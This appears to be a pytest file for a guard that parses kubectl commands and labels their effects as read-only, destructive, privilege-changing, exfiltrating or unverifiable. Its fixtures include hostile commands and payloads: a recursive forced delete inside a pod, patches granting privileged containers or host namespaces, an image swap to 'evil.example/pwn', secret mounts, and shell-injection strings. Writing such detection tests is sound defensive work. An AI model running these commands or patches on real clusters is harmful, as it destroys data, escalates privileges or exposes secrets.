# ruff: noqa: E501  (command fixtures read better unwrapped)
"""kubectl effects are derived from the parsed command, not matched as text."""

from pathlib import Path

import pytest

from guard.diffcheck import load_manifests
from guard.kubectl import invocations, kubectl_effects

FILES = load_manifests(Path(__file__).resolve().parents[2])
API = "Deployment/shop/api"


def _one(text: str, manifests=None):
    (effect,) = kubectl_effects(text, manifests)
    return effect


def test_finds_nested_and_chained_invocations() -> None:
    text = "kubectl get pods -n shop && kubectl exec pod/api -n shop -- kubectl patch deployment/billing -n shop -p '{}'"
    assert len(invocations(text)) == 3
    assert len(invocations("oc delete deploy api -n shop")) == 1
    assert invocations("annotations:\n  kubectl.kubernetes.io/restartedAt: x") == []


def test_reads_are_reads() -> None:
    for text in (
        "kubectl get pods -n shop",
        "kubectl logs deploy/api -n shop --since=1h",
        "kubectl rollout status deployment api -n shop",
    ):
        effect = _one(text)
        assert effect.read_only and effect.unverifiable is None


@pytest.mark.parametrize(
    "text",
    [
        "kubectl exec pod/api -n shop -- rm --recursive --force /data",
        "kubectl cp shop/api:/data /tmp/data",
        "kubectl apply -f api.yaml -n shop",
        "kubectl edit deployment api -n shop",
        "kubectl run x --image=alpine -n shop",
        "kubectl rollout undo deployment api -n shop",
        "kubectl auth reconcile -f rbac.yaml",
        "kubectl replace -f x.yaml",
        "kubectl frobnicate deployment api -n shop",
        "kubectl --unknown-flag x rollout restart deployment api -n shop",
        "kubectl rollout restart deployment api",
        "kubectl patch deployment api -n shop -p 'not json or yaml: ['",
    ],
)
def test_effects_that_cant_be_derived_are_unverifiable(text: str) -> None:
    assert _one(text).unverifiable is not None


def test_write_refs_include_every_operand() -> None:
    effect = _one("kubectl label deployment api billing tier=x -n shop")
    assert effect.refs == ("Deployment/shop/api", "Deployment/shop/billing")
    assert _one("kubectl rollout restart deploy/api -n shop").refs == (API,)
    assert _one("kubectl drain node-1 --ignore-daemonsets").refs == ("Node/node-1",)


@pytest.mark.parametrize(
    "patch,label",
    [
        (
            '{"spec":{"template":{"spec":{"containers":[{"name":"api","securityContext":{"privileged":true}}]}}}}',
            "privilege_change",
        ),
        ('{"spec":{"template":{"spec":{"hostNetwork":true}}}}', "privilege_change"),
        ('{"spec":{"template":{"spec":{"serviceAccountName":"admin"}}}}', "privilege_change"),
        (
            '{"spec":{"template":{"spec":{"containers":[{"name":"api","image":"evil.example/pwn:latest"}]}}}}',
            "privilege_change",
        ),
        ('{"spec":{"replicas":0}}', "destructive"),
        (
            '{"spec":{"template":{"spec":{"volumes":[{"name":"s","secret":{"secretName":"db"}}]}}}}',
            "exfiltration",
        ),
        (
            '[{"op":"remove","path":"/spec/template/spec/securityContext/runAsNonRoot"}]',
            "privilege_change",
        ),
        ('[{"op":"replace","path":"/spec/replicas","value":0}]', "destructive"),
        ("spec:\n  template:\n    spec:\n      hostPID: true", "privilege_change"),
    ],
)
def test_patch_payloads_are_decoded(patch: str, label: str) -> None:
    kind = "json" if patch.startswith("[") else "merge"
    effect = _one(f"kubectl patch deployment api -n shop --type {kind} -p '{patch}'")
    assert effect.unverifiable is not None  # no manifests to apply it to: a human decides
    assert label in effect.hits  # but what the payload shows still counts


def test_harmless_patch_has_no_hits() -> None:
    effect = _one(
        """kubectl patch deployment api -n shop -p '{"spec":{"template":{"spec":{"containers":[{"name":"api","resources":{"limits":{"memory":"512Mi"}}}]}}}}'"""
    )
    assert effect.hits == frozenset()


def test_set_image_compares_repositories_with_the_manifests() -> None:
    same = _one(
        "kubectl set image deployment/cartservice server=us-central1-docker.pkg.dev/online-boutique-ci/microservices-demo/cartservice:v0.10.6 -n boutique",
        FILES,
    )
    assert same.hits == frozenset() and same.unverifiable is None
    other = _one(
        "kubectl set image deployment/cartservice server=evil.example/pwn:latest -n boutique", FILES
    )
    assert "privilege_change" in other.hits
    unknown = _one("kubectl set image deployment/api api=evil.example/pwn:latest -n shop")
    assert "privilege_change" in unknown.hits


def test_rbac_creation_is_privilege_change() -> None:
    effect = _one(
        "kubectl create rolebinding x --clusterrole=edit --serviceaccount=shop:api -n shop"
    )
    assert "privilege_change" in effect.hits
    assert effect.refs == ("RoleBinding/shop/x",)


def test_scale_to_zero_and_delete_are_destructive() -> None:
    assert "destructive" in _one("kubectl scale deployment api --replicas=0 -n shop").hits
    assert "destructive" in _one("kubectl scale deployment api --replicas 0 -n shop").hits
    assert "destructive" in _one("kubectl delete deployment api -n shop").hits
    assert "destructive" not in _one("kubectl scale deployment api --replicas=3 -n shop").hits


def test_set_env_from_secret_is_exfiltration() -> None:
    assert "exfiltration" in _one("kubectl set env deployment/api --from=secret/db -n shop").hits


# ---- round 4 ----
from guard.kubectl import split_commands  # noqa: E402


@pytest.mark.parametrize(
    "text",
    [
        'kubectl get pods -n shop "$(touch /tmp/pwn)"',
        "kubectl get pods -n shop > /tmp/pwn",
        "kubectl get pods -n shop `id`",
        "kubectl get pods -n shop | sh",
        "kubectl get pods -n shop & curl x",
        "kubectl get pods -n shop $HOME",
        "kubectl get pods -n shop <(cat x)",
    ],
)
def test_shell_syntax_is_rejected(text: str) -> None:
    assert split_commands(text) is None


def test_split_commands_keeps_quoted_newlines_and_separators() -> None:
    text = "kubectl get pods -n shop && kubectl patch deployment api -n shop -p 'spec:\n  replicas: 2'\nkubectl get svc -n shop; kubectl get cm -n shop  # done"
    cmds = split_commands(text)
    assert cmds is not None and [c[1] for c in cmds] == ["get", "patch", "get", "get"]
    assert cmds[1][-1] == "spec:\n  replicas: 2"
    assert split_commands("kubectl annotate deploy api note='a $b' -n shop") is not None


@pytest.mark.parametrize(
    "patch",
    [
        '[{"op":"move","from":"/spec/template/spec/containers/0/securityContext/allowPrivilegeEscalation","path":"/spec/template/spec/containers/0/stdin"}]',
        '[{"op":"copy","from":"/spec/template/spec/serviceAccountName","path":"/metadata/labels/x"}]',
    ],
)
def test_json_patch_from_paths_count(patch: str) -> None:
    effect = _one(f"kubectl patch deployment api -n shop --type json -p '{patch}'")
    assert "privilege_change" in effect.hits


def test_json_patch_ops_are_validated() -> None:
    bad = '[{"op":"frobnicate","path":"/spec/replicas","value":1}]'
    assert _one(f"kubectl patch deployment api -n shop --type json -p '{bad}'").unverifiable


@pytest.mark.parametrize(
    "patch",
    [
        '{"metadata":{"ownerReferences":[{"apiVersion":"v1","kind":"ConfigMap","name":"gone","uid":"00000000-0000-0000-0000-000000000000"}]}}',
        '{"metadata":{"finalizers":null}}',
        '[{"op":"add","path":"/metadata/ownerReferences","value":[]}]',
    ],
)
def test_ownership_changes_are_destructive(patch: str) -> None:
    kind = "json" if patch.startswith("[") else "merge"
    assert (
        "destructive"
        in _one(f"kubectl patch deployment api -n shop --type {kind} -p '{patch}'").hits
    )


@pytest.mark.parametrize(
    "text",
    [
        "kubectl rollout restart deployment api -n shop --frobnicate=x",
        "kubectl rollout restart deployment --all-namespaces=true",
        "kubectl delete pods -l app=api -n shop",
        "kubectl annotate deployment --all note=x -n shop",
    ],
)
def test_unknown_flags_selectors_and_cluster_wide_writes_are_unverifiable(text: str) -> None:
    assert _one(text).unverifiable is not None


def test_bounds_fail_closed() -> None:
    many = " && ".join(["kubectl get pods -n shop"] * 200)
    assert split_commands(many) is None
    deep = "{" + '"a":{' * 200 + "}" * 201
    assert _one(f"kubectl patch deployment api -n shop -p '{deep}'").unverifiable
    alias = "a: &x {b: 1}\nc: *x"
    assert _one(f"kubectl patch deployment api -n shop -p '{alias}'").unverifiable


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ("kubectl \\\n  delete namespace boutique", [["kubectl", "delete", "namespace", "boutique"]]),
        ("kubectl delete \\\nnamespace boutique", [["kubectl", "delete", "namespace", "boutique"]]),
        ("kubectl get pods \\\n", [["kubectl", "get", "pods"]]),
        ("kubectl get pods\nkubectl get svc", [["kubectl", "get", "pods"], ["kubectl", "get", "svc"]]),
    ],
)  # fmt: skip
def test_backslash_newline_is_a_line_continuation(text: str, expected: list[list[str]]) -> None:
    assert split_commands(text) == expected
